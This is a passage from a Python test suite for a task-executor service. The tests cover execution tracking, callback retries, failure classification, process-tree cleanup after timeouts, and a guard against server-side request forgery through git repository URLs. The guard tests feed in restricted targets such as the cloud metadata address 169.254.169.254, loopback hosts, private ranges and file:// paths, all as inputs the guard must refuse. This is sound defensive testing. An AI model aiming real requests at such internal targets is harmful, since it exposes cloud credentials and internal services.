    )
    assert 'AUTOFLOW_CALLBACK_TOKEN' not in env
    assert env['AUTOFLOW_ADMIN_API_URL'] == 'http://admin.local'
    assert env['AUTOFLOW_EXECUTOR_ADDRESS'] == 'pub:9000'


# ---------------------------------------------------------------------------
# E1/E7 (CONSISTENCY round): live-execution registry + duplicate-accept guard
# ---------------------------------------------------------------------------

def test_register_live_execution_rejects_duplicate():
    """E7 unit: the registry's check-and-insert is atomic; a second register
    for the same id returns None (the route maps that to 400)."""
    from routers import execute as execute_module

    entry = execute_module.register_live_execution('exec-dup-unit')
    assert entry is not None
    assert execute_module.execution_exists('exec-dup-unit')
    assert execute_module.register_live_execution('exec-dup-unit') is None
    execute_module.unregister_live_execution('exec-dup-unit')
    assert not execute_module.execution_exists('exec-dup-unit')


def test_list_active_execution_ids_reflects_registry():
    """E1: the heartbeat getter mirrors the registry contents exactly."""
    from routers import execute as execute_module

    assert execute_module.list_active_execution_ids() == []
    execute_module.register_live_execution('exec-a')
    execute_module.register_live_execution('exec-b')
    assert sorted(execute_module.list_active_execution_ids()) == ['exec-a', 'exec-b']


def test_execute_module_registers_heartbeat_provider():
    """E1 wiring: routers/execute registers its registry getter with the
    scheduler at import time (node STALE-01 provider pattern — avoids the
    scheduler <-> routes import cycle)."""
    import scheduler as sched_module
    from routers import execute as execute_module

    execute_module.register_live_execution('exec-wired')
    try:
        assert sched_module._running_execution_ids_provider() == ['exec-wired']
    finally:
        execute_module.unregister_live_execution('exec-wired')


def test_execute_duplicate_execution_id_returns_409(auth_client, monkeypatch):
    """E7 (node execute.ts parity): a second /execute for an
    executionId still live on this executor (queued/prepare/running) is
    refused with 409 — the 429→BullMQ retry chain can otherwise re-dispatch a
    merely-slow execution and double-run it."""
    from routers import execute as execute_module

    class FakeTaskHandle:
        def add_done_callback(self, cb):
            pass

    def fake_create_task(coro):
        coro.close()
        return FakeTaskHandle()

    monkeypatch.setattr(execute_module.asyncio, 'create_task', fake_create_task)
    original = sched.running_count
    sched.running_count = 0
    try:
        body = {
            'executionId': 'exec-double-dispatch',
            'task': {'name': 't', 'runtime': 'python', 'script': 'pass'},
        }
        first = auth_client.post('/api/execute', json=body)
        second = auth_client.post('/api/execute', json=body)
    finally:
        sched.running_count = original

    assert first.status_code == 200
    assert first.json()['status'] == 'accepted'
    assert second.status_code == 409
    assert '已在本执行器上活跃' in second.json()['detail']
    # the rejected duplicate must not leak a second registry entry
    assert list(execute_module._live_executions) == ['exec-double-dispatch']


def test_run_and_callback_unregisters_after_terminal_callback(monkeypatch):
    """E1: once the terminal callback path completes the execution must leave
    the live registry — the heartbeat stops claiming liveness for it."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    async def fake_run_task(req, entry=None):
        return {'success': True, 'logs': '', 'exitCode': 0, 'durationMs': 1}

    class OkClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            return _FakeResponse(200)

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', OkClient)
    _patch_callback_env(monkeypatch)

    entry = execute_module.register_live_execution('exec-lifecycle')
    original = sched.running_count
    sched.running_count = 1
    try:
        asyncio.run(execute_module._run_and_callback(
            ExecuteRequest(executionId='exec-lifecycle', task={'name': 'n'}), entry))
    finally:
        sched.running_count = original

    assert not execute_module.execution_exists('exec-lifecycle')


# ---------------------------------------------------------------------------
# E3 (CONSISTENCY round): callback 401 self-heal via auth.request_with_self_heal
# ---------------------------------------------------------------------------

def test_callback_401_self_heals_with_fresh_token(monkeypatch):
    """A 401 (admin rotated our per-executor token) triggers ONE
    force_token_refresh + retry with the fresh bearer — same posture as the
    heartbeat (R11) and node admin-client.request (R10 gap #3)."""
    import auth as auth_module
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest
    from unittest.mock import AsyncMock

    monkeypatch.setattr(auth_module, 'force_token_refresh',
                        AsyncMock(return_value='fresh-token'))
    calls = []

    class HealingClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            calls.append(dict(headers))
            return _FakeResponse(401 if len(calls) == 1 else 200)

    async def fake_run_task(req, entry=None):
        return {'success': True, 'logs': '', 'exitCode': 0, 'durationMs': 1}

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', HealingClient)
    _patch_callback_env(monkeypatch)
    # override the helper's None: simulate a stale dynamic token in play
    monkeypatch.setattr(execute_module, 'get_current_token',
                        AsyncMock(return_value='stale-token'))

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-heal', task={'name': 'n'})))

    assert len(calls) == 2
    assert calls[0]['Authorization'] == 'Bearer stale-token'
    assert calls[1]['Authorization'] == 'Bearer fresh-token'


def test_callback_persistent_401_goes_through_retry_loop(monkeypatch):
    """E3: 401 left the non-retryable branch — when the heal is unavailable
    (force_token_refresh → None, admin unreachable) the persistent 401 now
    consumes the full 3-attempt + backoff budget instead of being dropped on
    attempt 1."""
    import auth as auth_module
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest
    from unittest.mock import AsyncMock

    monkeypatch.setattr(auth_module, 'force_token_refresh', AsyncMock(return_value=None))
    calls = []

    class Always401Client:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            calls.append(url)
            return _FakeResponse(401)

    async def fake_run_task(req, entry=None):
        return {'success': True, 'logs': '', 'exitCode': 0, 'durationMs': 1}

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', Always401Client)
    monkeypatch.setattr(execute_module, 'CALLBACK_RETRY_BASE_DELAY_SECONDS', 0)
    _patch_callback_env(monkeypatch)

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-401-loop', task={'name': 'n'})))

    assert len(calls) == execute_module.CALLBACK_RETRY_ATTEMPTS


def test_callback_prefers_dynamic_token(monkeypatch):
    """E3: the callback bearer now comes from auth.get_current_token (dynamic
    per-executor token, node callback.ts post() parity) instead of the
    startup settings snapshot only."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest
    from unittest.mock import AsyncMock

    posted_headers = []

    async def fake_run_task(req, entry=None):
        return {'success': True, 'logs': '', 'exitCode': 0, 'durationMs': 1}

    class RecordingClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def post(self, url, json, headers):
            posted_headers.append(dict(headers))
            return _FakeResponse(200)

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', RecordingClient)
    _patch_callback_env(monkeypatch)
    monkeypatch.setattr(execute_module, 'get_current_token',
                        AsyncMock(return_value='dynamic-current'))

    asyncio.run(execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-dyn-token', task={'name': 'n'})))

    assert posted_headers[0]['Authorization'] == 'Bearer dynamic-current'


# ── BUG-10: 失败分类细化 ──────────────────────────────────────────────────────

def test_refine_failure_reason_git_variants():
    from routers.execute import _refine_failure_reason as r
    assert r("git clone failed: exit 128") == 'git_fetch_failed'
    assert r("git fetch failed after 60s") == 'git_fetch_failed'
    assert r("Command '['git', 'clone', '--bare', 'url']' returned non-zero exit status 128.") == 'git_fetch_failed'
    assert r("git checkout failed for ref 'main'") == 'git_fetch_failed'


def test_refine_failure_reason_dependency_variants():
    from routers.execute import _refine_failure_reason as r
    assert r("uv pip install failed: no matching distribution") == 'dependency_install_failed'
    assert r("uv venv failed: BrokenPipe") == 'dependency_install_failed'
    assert r("uv venv timed out after 600s (uv process killed)") == 'dependency_install_failed'
    assert r("Dependency installation failed") == 'dependency_install_failed'


def test_refine_failure_reason_runtime_missing_variants():
    from routers.execute import _refine_failure_reason as r
    assert r("No such file or directory: 'uv'") == 'runtime_missing'
    assert r("No such file or directory: '/root/.local/bin/uv'") == 'runtime_missing'
    assert r("runtime not supported on this executor") == 'runtime_missing'


def test_refine_failure_reason_none_for_unclassified():
    from routers.execute import _refine_failure_reason as r
    assert r("") is None
    assert r("script blew up: ZeroDivisionError") is None
    assert r("killed by admin request") is None


def test_run_and_callback_attaches_refined_reason_on_prepare_exception(monkeypatch):
    """prepare 阶段 raise（uv pip install failed）→ 回调带 dependency_install_failed。"""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest
    from types import SimpleNamespace
    from unittest.mock import AsyncMock

    posted = {}

    class FakeAsyncClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *a):
            return False

        async def post(self, url, json, headers):
            posted['json'] = json
            return SimpleNamespace(status_code=200)

    async def fake_run_task(req, entry=None):
        raise RuntimeError('uv pip install failed: no matching distribution')

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', FakeAsyncClient)
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'tok')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')
    monkeypatch.setattr(execute_module.settings, 'executor_address_public', 'exec:9000')
    monkeypatch.setattr(execute_module, 'get_current_token', AsyncMock(return_value=None))

    req = ExecuteRequest(
        executionId='exec-refine-reason',
        task={'name': 'noop', 'runtime': 'python'},
    )
    asyncio.run(execute_module._run_and_callback(req))

    items = posted['json']
    assert items[0]['status'] == 'failed'
    assert items[0]['failureReason'] == 'dependency_install_failed'


# ---------------------------------------------------------------------------
# SEC-NEW-2: S7 gitRepo 私网守卫的 EXECUTOR_ALLOW_PRIVATE_NETWORK 开关
# （镜像 admin-api safe-http.util.ts 同名变量；loopback 裁定见 ADR 注释）
# ---------------------------------------------------------------------------

def _git_repo_request(execution_id: str, git_repo: str):
    from routers.execute import ExecuteRequest
    return ExecuteRequest(
        executionId=execution_id,
        task={'runtime': 'python', 'entrypoint': 'main.py', 'gitRepo': git_repo},
    )


def _patch_public_dns(monkeypatch, address: str = '93.184.216.34'):
    """把所有主机名解析成公网地址（与 test_zip_channel.py 的同名 helper 同法）。

    Round6-P3-1 起 gitRepo 的闸与 packageUrl **同源**（`_package_url_host_denied`
    → `_host_is_restricted`），即会**真实解析**主机名、解析失败一律 fail-closed。
    测试沙箱/离线 CI 里 `gitlab.example.internal` 这类名字永远解析不出来，不注入
    替身的话「公网 gitRepo 正常走到 checkout」会因为 DNS 而非主题失败。
    SSRF 用例各自覆盖自己的解析结果（不调用本 helper）。
    """
    from routers import execute as execute_module
    monkeypatch.setattr(
        execute_module.socket, 'getaddrinfo',
        lambda *a, **k: [(2, 1, 6, '', (address, 0))],
    )


def test_s7_gitrepo_private_network_default_denied(tmp_path, monkeypatch):
    """默认（allow_private_network=False）：RFC1918 与 loopback gitRepo 全拒——
    SEC-NEW-2 前的现状回归，安全姿态零变化。"""
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', False)

    for i, repo in enumerate([
        'https://10.1.2.3/gitlab/org/repo.git',        # 10/8
        'https://172.16.0.7/gitlab/org/repo.git',      # 172.16/12 下界
        'https://172.31.255.1/gitlab/org/repo.git',    # 172.16/12 上界
        'https://192.168.1.10/gitlab/org/repo.git',    # 192.168/16
        'https://localhost/gitlab/org/repo.git',       # loopback 主机名
        'https://127.0.0.1/gitlab/org/repo.git',       # loopback IP
    ]):
        with pytest.raises(HTTPException) as exc:
            asyncio.run(run_task(_git_repo_request(f'exec-s7-def-{i}', repo)))
        assert exc.value.status_code == 400
        assert '指向受限网络地址' in str(exc.value.detail), repo


def test_s7_gitrepo_private_network_allowed_rfc1918(tmp_path, monkeypatch):
    """开关开启：RFC1918 三段 gitRepo 放行（内网 GitLab 拓扑）。

    放行路径后续会真正 clone，这里只断言 S7 不再 400——用不存在的
    gitRepo 让守卫通过后的 clone 抛非 S7 的错误（HTTPException detail
    为 git 失败而非 restricted address），或者更直接：monkeypatch
    git_checkout_to 记录调用参数。"""
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)

    seen = []

    def fake_checkout(repo_url, ref, dest):
        seen.append(repo_url)

    monkeypatch.setattr(execute_module, 'git_checkout_to', fake_checkout)

    for i, repo in enumerate([
        'https://10.1.2.3/gitlab/org/repo.git',
        'https://172.16.0.7/gitlab/org/repo.git',
        'https://172.31.255.1/gitlab/org/repo.git',
        'https://192.168.1.10/gitlab/org/repo.git',
    ]):
        asyncio.run(run_task(_git_repo_request(f'exec-s7-allow-{i}', repo)))
        assert repo in seen, repo


def test_s7_gitrepo_loopback_still_denied_with_switch_on(tmp_path, monkeypatch):
    """loopback 裁定（对齐 admin-api assertSafeGitRepoUrl 的 git face 语义）：
    EXECUTOR_ALLOW_PRIVATE_NETWORK=true 也**不放行** loopback——admin 侧
    EXECUTOR_ALLOW_PRIVATE_NETWORK 只门控 assertSafeExecutorUrl（executor
    地址 face），git face 对 127.0.0.0/8、::1 无条件拒绝，本守卫镜像之。"""
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)

    for i, repo in enumerate([
        'https://localhost/gitlab/org/repo.git',
        'https://127.0.0.1/gitlab/org/repo.git',
        'ssh://git@127.0.0.1:2222/org/repo.git',
        'git@localhost:org/repo.git',
    ]):
        with pytest.raises(HTTPException) as exc:
            asyncio.run(run_task(_git_repo_request(f'exec-s7-lo-{i}', repo)))
        assert exc.value.status_code == 400
        assert '指向受限网络地址' in str(exc.value.detail), repo


def test_s7_gitrepo_public_unaffected_by_switch(tmp_path, monkeypatch):
    """非私网 gitRepo 不受开关影响：默认与开启两种姿态下均正常走到
    checkout（S7 不拦）。

    Round6-P3-1：闸门改为与 packageUrl 同源（真实 DNS 解析）。下表的
    `gitlab.example.internal` / `git.example.com` 在沙箱与离线 CI 里都解析不出来，
    故显式注入「解析成公网地址」的替身——本用例的主体是**开关语义**，不是 DNS。
    """
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    _patch_public_dns(monkeypatch)
    seen = []

    def fake_checkout(repo_url, ref, dest):
        seen.append(repo_url)

    monkeypatch.setattr(execute_module, 'git_checkout_to', fake_checkout)

    public_repos = [
        'https://example.com/org/repo.git',
        'https://gitlab.example.internal/org/repo.git',
        'ssh://git@git.example.com/org/repo.git',
        'git@example.com:org/repo.git',
    ]
    for allow in (False, True):
        monkeypatch.setattr(execute_module.settings, 'allow_private_network', allow)
        seen.clear()
        for i, repo in enumerate(public_repos):
            asyncio.run(run_task(_git_repo_request(f'exec-s7-pub-{allow}-{i}', repo)))
            assert repo in seen, repo


def test_s7_gitrepo_scheme_whitelist_kept_under_switch(tmp_path, monkeypatch):
    """scheme 白名单（http(s)/git@/ssh://）在开关开启时保持不变——
    file:// 等任意 scheme 仍被 400。"""
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)

    for i, repo in enumerate([
        'file:///tmp/evil/repo.git',
        'ftp://example.com/org/repo.git',
        '/etc/evil',
    ]):
        with pytest.raises(HTTPException) as exc:
            asyncio.run(run_task(_git_repo_request(f'exec-s7-scheme-{i}', repo)))
        assert exc.value.status_code == 400
        assert '不允许的 gitRepo URL 协议' in str(exc.value.detail), repo


# ---------------------------------------------------------------------------
# Round6-P3-1（八域审计第 6 轮，执行器域 P3）：gitRepo 的 SSRF 闸**复用**
# packageUrl 的共享判据（`_package_url_host_denied`），不再自己维护裸正则
#
# 缺陷形态：旧实现是两条字符串正则（`private_ip_pattern` / `loopback_pattern`），
# 只认 RFC1918 点分十进制与 `localhost`/`127.x`，于是下面四类地址**全部放行**
# 并直接成为 `git clone` 的出站目标：
#   · 169.254.169.254 —— 云元数据（link-local，SSRF 头号目标）；
#   · [::1]           —— IPv6 回环；
#   · 0.0.0.0         —— 未指定地址；
#   · 100.64.0.1      —— CGNAT 100.64.0.0/10。
# 同一类地址在 packageUrl 通道上早已被拒 —— 一个 SSRF 目标不该因为「从哪个字段
# 进来」而得到相反裁定，这就是「判定必须同源」的意思。
# ---------------------------------------------------------------------------

# 四个地址 × 三种形态（http / ssh:// / scp-like）。形态差异是真实绕过面：
# urlsplit 对 scp-like 给不出 hostname（没有 `//` 段），必须独立解析才对得上。
_RESTRICTED_GIT_REPOS = [
    # 169.254.169.254（云元数据）
    'https://169.254.169.254/latest/meta-data/repo.git',
    'ssh://git@169.254.169.254:22/org/repo.git',
    'git@169.254.169.254:org/repo.git',
    # [::1]（IPv6 回环）
    'https://[::1]/org/repo.git',
    'ssh://git@[::1]:22/org/repo.git',
    # 0.0.0.0（未指定）
    'https://0.0.0.0/org/repo.git',
    'git@0.0.0.0:org/repo.git',
    # 100.64.0.1（CGNAT）
    'https://100.64.0.1/org/repo.git',
    'ssh://git@100.64.0.1/org/repo.git',
]


@pytest.mark.parametrize('repo', _RESTRICTED_GIT_REPOS)
def test_round6_gitrepo_restricted_addresses_denied_when_switch_off(
        tmp_path, monkeypatch, repo):
    """开关关闭（默认）：四类地址一律 400，且**绝不进入 checkout**。"""
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', False)
    checkout_calls = []
    monkeypatch.setattr(
        execute_module, 'git_checkout_to',
        lambda *a, **k: checkout_calls.append(a),
    )

    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(_git_repo_request('exec-r6-p3-1-off', repo)))

    assert exc.value.status_code == 400
    assert '指向受限网络地址' in str(exc.value.detail)
    assert checkout_calls == [], '受限地址必须在 clone 之前就被拒'


@pytest.mark.parametrize('repo', [
    'https://169.254.169.254/latest/meta-data/repo.git',
    'ssh://git@169.254.169.254:22/org/repo.git',
    'git@169.254.169.254:org/repo.git',
    'https://0.0.0.0/org/repo.git',
    'git@0.0.0.0:org/repo.git',
    'https://100.64.0.1/org/repo.git',
    'ssh://git@100.64.0.1/org/repo.git',
])
def test_round6_gitrepo_switch_on_rejects_contract_denied_classes(
        tmp_path, monkeypatch, repo):
    """开关开启：**非 privateIPv4 的受限类一律仍拒**（契约 `switch.semantics`）。

    R62（ADR-032 落地）翻案说明：本条此前按 node **旧** `routes/execute.ts` 的两条
    正则（`privateIpPattern` / `loopbackPattern`，开关开启只拦 loopback）钉住
    「放行到 checkout」。node 早已把该面换成 `assertGitRepoNetworkPolicy`
    （`git-repo-network-policy.ts` 的 `categoryAllowed`：**开关只放行 privateIPv4**），
    旧正则只剩注释里的历史记录 ⇒ 同一字段 `task.gitRepo` 在现代 node 上是 400 拒绝。
    python 与 packageUrl 共用同一判据（`_package_url_host_denied`），故此处同步改为
    拒绝：此前正是「同一契约、两端相反结论」的实证之一（ADR-032 §动机）。
    """
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)
    seen = []
    monkeypatch.setattr(
        execute_module, 'git_checkout_to',
        lambda repo_url, ref, dest: seen.append(repo_url),
    )

    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(_git_repo_request('exec-r6-p3-1-on', repo)))

    assert exc.value.status_code == 400
    assert '指向受限网络地址' in str(exc.value.detail)
    assert seen == [], '受限地址必须在 clone 之前就被拒（开关开启也一样）'


@pytest.mark.parametrize('repo', [
    'https://[::1]/org/repo.git',
    'ssh://git@[::1]:22/org/repo.git',
    'https://localhost/org/repo.git',
    'https://127.0.0.1/org/repo.git',
])
def test_round6_gitrepo_loopback_denied_even_with_switch_on(
        tmp_path, monkeypatch, repo):
    """loopback **不随开关放行**——`_package_url_host_denied` 的最后一条裁定。

    这是本仓既有的、有 ADR 的收紧（packageUrl 通道同款，见
    `test_loopback_is_never_allowed_even_with_private_network_enabled`）。
    与 node 的差距如实记录：node 的 `loopbackPattern` 只认 `localhost`/`127.x`，
    漏 IPv6 回环 `[::1]`；本侧按地址族判定，`[::1]` 同样拒——方向是更严，不是分叉。
    """
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)
    checkout_calls = []
    monkeypatch.setattr(
        execute_module, 'git_checkout_to',
        lambda *a, **k: checkout_calls.append(a),
    )

    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(_git_repo_request('exec-r6-p3-1-lo', repo)))

    assert exc.value.status_code == 400
    assert '指向受限网络地址' in str(exc.value.detail)
    assert checkout_calls == []


def test_round6_gitrepo_dns_name_resolving_to_private_is_denied(
        tmp_path, monkeypatch):
    """真实 DNS 解析补掉旧注释自认的「已知差距」。

    `https://internal.corp/x.git` 字符串里没有任何私网字样，旧正则必然放行。
    现在与 packageUrl 同源：解析出的每个地址都要过受限判定（admin 侧
    `assertSafeGitRepoUrl` 走 `lookup(host,{all:true})`，同姿态）。
    """
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'allow_private_network', False)
    monkeypatch.setattr(
        execute_module.socket, 'getaddrinfo',
        lambda *a, **k: [(2, 1, 6, '', ('10.0.0.7', 0))],
    )

    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(_git_repo_request('exec-r6-p3-1-dns', 'https://internal.corp/org/repo.git')))

    assert exc.value.status_code == 400
    assert '指向受限网络地址' in str(exc.value.detail)


def test_round6_gitrepo_host_without_hostname_is_invalid(tmp_path, monkeypatch):
    """`https:///x.git` 这类没有主机名的形态给可判定原因（不是「受限网络地址」）。"""
    from routers import execute as execute_module
    from routers.execute import run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))

    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(_git_repo_request('exec-r6-p3-1-nohost', 'https:///x.git')))

    assert exc.value.status_code == 400
    assert '无效的 gitRepo URL' in str(exc.value.detail)


def test_round6_gitrepo_gate_is_the_shared_one_not_a_second_copy():
    """结构性钉死：gitRepo 不得再长出第二份地址判定。

    反证：把旧的 `private_ip_pattern` / `loopback_pattern` 恢复进代码行 → 本用例红。
    （注释里保留这两个名字是刻意的——它们记录缺陷形态，故只扫**非注释行**。）
    """
    from routers import execute as execute_module

    src = Path(execute_module.__file__).read_text(encoding='utf-8')
    code = '\n'.join(
        line for line in src.split('\n')
        if not line.strip().startswith('#')
    )
    assert 'private_ip_pattern' not in code, 'gitRepo 又出现了第二套私网正则'
    assert 'loopback_pattern' not in code, 'gitRepo 又出现了第二套 loopback 正则'
    assert '_package_url_host_denied(git_host)' in code, (
        'gitRepo 闸必须复用共享判据 `_package_url_host_denied`'
    )


# ---------------------------------------------------------------------------
# E-45（DEEP_REVIEW 0ef3bbe）：pull 领取被拒回调的 failureReason 行为级回归
# ---------------------------------------------------------------------------

def test_reject_pulled_execution_callback_carries_failure_reason(monkeypatch):
    """E-42/E-45: pull 领取被拒（容量竞态）的 failed 回调必须显式带
    failureReason（旧版不发，admin 端靠 inferFailureReason 兜底，观测口径模糊）。"""
    from unittest.mock import AsyncMock
    from routers import execute as execute_module

    captured = {}

    async def fake_send(url, payload, token):
        captured['url'] = url
        captured['payload'] = payload

    monkeypatch.setattr(execute_module, '_send_callback_with_retry', fake_send)
    monkeypatch.setattr(execute_module, 'get_current_token', AsyncMock(return_value='tok'))

    asyncio.run(execute_module.reject_pulled_execution(
        'exec-reject-1', 'no capacity', traceparent='00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01'))

    assert captured['payload']['executionId'] == 'exec-reject-1'
    assert captured['payload']['status'] == 'failed'
    assert captured['payload']['failureReason'] == 'unknown'
    assert captured['payload']['traceparent'] == '00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01'
    assert '执行器拒绝了拉取到的派发任务' in captured['payload']['errorMessage']


# ---------------------------------------------------------------------------
# E-42（DEEP_REVIEW 0ef3bbe）②：TASK_NAME 必须显式 str()——上游 DTO 误传
# 数字/对象时，非 str 值会让 subprocess env 构造抛 TypeError，任务失败原因
# 难定位（node 侧用 String(task.name || '')）。
# ---------------------------------------------------------------------------


@pytest.mark.parametrize('raw_name,expected', [
    (12345, '12345'),
    (True, 'True'),
    (None, ''),      # node `String(task.name || '')` 对齐：falsy → 空串
    (0, ''),         # 同上
    ('plain', 'plain'),
])
def test_task_name_is_coerced_to_str_in_child_env(monkeypatch, tmp_path, raw_name, expected):
    import asyncio

    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    captured: dict = {}

    class Stop(Exception):
        pass

    async def fake_spawn(*cmd, **kwargs):
        captured.update(kwargs)
        raise Stop('spawn intercepted')

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    req = execute_module.ExecuteRequest(
        executionId='exec-taskname',
        task={'name': raw_name, 'runtime': 'python', 'script': 'pass'},
    )
    try:
        asyncio.run(execute_module.run_task(req))
    except Stop:
        pass

    assert 'env' in captured, 'spawn was never reached — test wiring is wrong'
    assert captured['env']['TASK_NAME'] == expected
    # 同一口径：TASK_ID 也必须是 str
    assert isinstance(captured['env']['TASK_ID'], str)


# ---------------------------------------------------------------------------
# Round6-P2-A（八域审计第 6 轮 · executor 段）：prepare 超时必须**整树杀**
#
# 缺陷：_run_prepare_cmd 用 subprocess.run(timeout=…)，超时只 kill 直接子进程。
# launcher 是 exec 换镜像（同 pid），但它 exec 出来的 git 会再 spawn
# git-remote-https / index-pack / 钩子脚本——这些孙进程在直接子进程被 kill 后
# 成孤儿，继续写**共享的** .git_cache，下一次 prepare 可能读到半写状态。
# node 侧 run-command.ts 的超时恒走 killProcessTree（process.kill(-pid) 组杀 /
# win32 taskkill /T /F），本组用例钉住 python 侧的同款语义。
# ---------------------------------------------------------------------------


def _pid_is_dead(pid: int) -> bool:
    """进程是否已死（僵尸一并判死）。

    ``os.kill(pid, 0)`` 只做**存在性**探测：已被 SIGKILL、但父进程尚未 wait 的
    子进程会以僵尸（``Z``）形态继续占着 pid，此时 kill(0) 仍成功。僵尸不再执行
    任何代码（对 .git_cache 的写入已经终止），故按状态位一并判死——判据取
    ``/proc/<pid>/stat`` 的第 3 字段（comm 可能含空格/括号，从最后一个 ')' 之后切）。
    非 Linux 无 /proc 时退化为纯存在性探测。
    """
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return True
    except PermissionError:  # pragma: no cover - 不属本用例场景
        return False
    try:
        with open(f'/proc/{pid}/stat', 'rb') as handle:
            raw = handle.read().decode('utf-8', 'replace')
    except OSError:
        return True  # 无 /proc（非 Linux）或进程已消失
    state = raw[raw.rfind(')') + 1:].split()
    return bool(state) and state[0] == 'Z'


def _wait_for_file(path, timeout: float = 5.0) -> bool:
    """等文件出现（R13：launcher 冷启动 + sh 落盘 pidfile 的延迟可达数秒）。"""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if path.exists():
            return True
        time.sleep(0.02)
    return path.exists()


def _wait_for_pid_dead(pid: int, timeout: float = 5.0) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if _pid_is_dead(pid):
            return True
        time.sleep(0.05)
    return _pid_is_dead(pid)


@pytest.mark.skipif(sys.platform == 'win32', reason='POSIX 进程组/整树杀语义')
def test_prepare_timeout_kills_grandchild_process_tree(tmp_path):
    """超时后**孙进程必须一并死**（孤儿会继续写共享 .git_cache）。

    反证：改动前 ``subprocess.run(timeout=…)`` 只 kill 直接子进程，``sleep``
    孙进程存活到自然退出 → 本用例红（见报告里的还原验证）。
    """
    from routers import execute as execute_module

    pidfile = tmp_path / 'grandchild.pid'
    # sh 在同一进程组里起一个长睡孙进程（sleep 60 兜底：即使断言失败也不会
    # 留一个 300s 的野进程）。sleep 的自然寿命远长于本用例的等待窗口。
    cmd = ['/bin/sh', '-c', f'sleep 60 & echo $! > {pidfile}; wait']

    with pytest.raises(subprocess.TimeoutExpired) as excinfo:
        execute_module._run_prepare_cmd(cmd, None, timeout=1.0)

    # ① 本缺陷的判据（**先断**，还原修复时红在这条上）：孙进程必须死。
    grandchild = int(pidfile.read_text().strip())
    assert _wait_for_pid_dead(grandchild), (
        f'孙进程 pid={grandchild} 在 prepare 超时后仍然活着（孤儿进程未被组杀）'
    )

    # ② 异常对象与 subprocess.run 时代同义：cmd 是**未包装**的真实命令、
    # 文案仍是 "Command '...' timed out after N seconds"（分类规则的输入面）。
    assert excinfo.value.cmd == cmd
    assert excinfo.value.timeout == 1.0
    assert 'timed out after 1.0 seconds' in str(excinfo.value)


@pytest.mark.skipif(sys.platform == 'win32', reason='POSIX 进程组/整树杀语义')
def test_prepare_timeout_via_launcher_kills_tree_and_keeps_real_cmd(tmp_path, monkeypatch):
    """生产路径（launcher 包装 + RLIMIT）下的超时：孙进程死、文案不泄漏 launcher argv、
